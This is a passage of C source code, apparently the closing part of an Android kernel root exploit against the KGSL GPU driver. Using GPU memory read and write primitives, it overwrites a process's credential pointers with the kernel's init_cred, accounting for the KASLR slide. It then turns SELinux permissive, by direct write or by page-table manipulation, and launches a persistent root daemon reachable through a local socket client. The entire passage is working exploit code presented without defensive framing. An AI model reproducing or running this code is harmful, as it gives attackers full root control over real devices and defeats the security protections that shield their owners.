        if (gpu_write64(&gpu, found_va + REAL_CRED_OFFSET, cred_address) != 0 ||
            gpu_write64(&gpu, found_va + SUBJECTIVE_CRED_OFFSET, cred_address) != 0 ||
            gpu_read64(&gpu, found_va + REAL_CRED_OFFSET, &real_cred_check) != 0 ||
            gpu_read64(&gpu, found_va + SUBJECTIVE_CRED_OFFSET, &cred_check) != 0 ||
            real_cred_check != cred_address || cred_check != cred_address) {
            fprintf(stderr, "fake credential pointer verification failed\n");
            goto out_gpu;
        }
    }
use_init_cred:
    {
        uint64_t init_cred = INIT_CRED_NOKASLR + shared->kaslr_slide;
        uint64_t real_cred_check = 0;
        uint64_t cred_check = 0;
        if (gpu_write64(&gpu, found_va + REAL_CRED_OFFSET, init_cred) != 0 ||
            gpu_write64(&gpu, found_va + SUBJECTIVE_CRED_OFFSET, init_cred) != 0 ||
            gpu_read64(&gpu, found_va + REAL_CRED_OFFSET, &real_cred_check) != 0 ||
            gpu_read64(&gpu, found_va + SUBJECTIVE_CRED_OFFSET, &cred_check) != 0 ||
            real_cred_check != init_cred || cred_check != init_cred)
            goto out_gpu;
    }
    printf("INIT_CRED_SWITCH_CONFIRMED\n");
    __atomic_store_n(&shared->stage, 2, __ATOMIC_RELEASE);
    for (unsigned int i = 0; i < 3000; ++i) {
        if (__atomic_load_n(&shared->stage, __ATOMIC_ACQUIRE) >= 3)
            break;
        usleep(10000);
    }
    if (shared->stage < 3) {
        fprintf(stderr, "Root executor confirmation timed out\n");
        goto out_gpu;
    }
    printf("ROOT_STAGE uid_result=%d cred=0x%llx slide=0x%llx %s\n",
           shared->root_result, (unsigned long long)shared->cred,
           (unsigned long long)shared->kaslr_slide, shared->error);
    printf("SELINUX_MODE=%s context=%s\n",
           selinux_mode_name(shared->selinux_mode), shared->selinux_context);
    if (shared->selinux_fs_attempted) {
        printf("SELINUX_FS_ATTEMPT success=%d errno=%d readback_permissive=%d\n",
               shared->selinux_fs_success, shared->selinux_fs_errno,
               shared->selinux_enforce_after);
    }
    int need_page_selinux = 0;
    if (shared->selinux_mode == SELINUX_MODE_PAGE)
        need_page_selinux = 1;
    else if (shared->selinux_mode == SELINUX_MODE_AUTO &&
             !shared->selinux_fs_success)
        need_page_selinux = 1;
    if (need_page_selinux) {
        if (disable_selinux_via_pagetables(&gpu) == 0)
            printf("SELINUX_PAGE_WRITE_CONFIRMED\n");
        else
            printf("SELINUX_PAGE_WRITE_FAILED\n");
    }
    free_mmap_spray();
    if (shared->root_result != 0) {
        uint64_t init_cred = INIT_CRED_NOKASLR + shared->kaslr_slide;
        uint64_t real_cred_check = 0;
        uint64_t cred_check = 0;
        if (gpu_write64(&gpu, found_va + REAL_CRED_OFFSET, init_cred) != 0 ||
            gpu_write64(&gpu, found_va + SUBJECTIVE_CRED_OFFSET, init_cred) != 0 ||
            gpu_read64(&gpu, found_va + REAL_CRED_OFFSET, &real_cred_check) != 0 ||
            gpu_read64(&gpu, found_va + SUBJECTIVE_CRED_OFFSET, &cred_check) != 0 ||
            real_cred_check != init_cred || cred_check != init_cred)
            goto out_gpu;
        shared->root_result = 0;
        printf("INIT_CRED_FALLBACK_CONFIRMED\n");
    }
    {
        char enforce_after = read_enforce_mode();
        shared->selinux_enforce_after = (enforce_after == '0');
        printf("SELINUX_ENFORCE_AFTER=%c permissive=%d\n",
               enforce_after, shared->selinux_enforce_after);
        if (shared->selinux_enforce_after)
            printf("SELINUX_PERMISSIVE_CONFIRMED\n");
        else
            printf("SELINUX_STILL_ENFORCING\n");
    }
    printf("PRE_CLEANUP_DAEMON_STAGE=%d\n", shared->daemon_stage);
    stop_spray(shared, created, selected_pid);
    created = 0;
    for (unsigned int i = 0; i < 500; ++i) {
        if (__atomic_load_n(&shared->daemon_stage, __ATOMIC_ACQUIRE) != 0)
            break;
        usleep(10000);
    }
    printf("DAEMON_STAGE=%d errno=%d\n", shared->daemon_stage, shared->daemon_errno);
    if (shared->daemon_stage != 1)
        goto out_gpu;
    __atomic_store_n(&shared->stage, 4, __ATOMIC_RELEASE);
    printf("ROOT_DAEMON_READY selinux_permissive=%d socket=%s client=%s su -c id\n",
           shared->selinux_enforce_after, ROOT_SOCKET, "/data/local/tmp/kgsl_root");
    rc = 0;

out_gpu:
    free(page);
    if (mmap_spray_done != 0)
        free_mmap_spray();
    gpu_cleanup(&gpu);
out:
    if (created != 0)
        stop_spray(shared, created, 0);
    if (root_listener >= 0)
        close(root_listener);
    if (root_log_fd >= 0)
        close(root_log_fd);
    if (root_null_fd >= 0)
        close(root_null_fd);
    return rc;
}
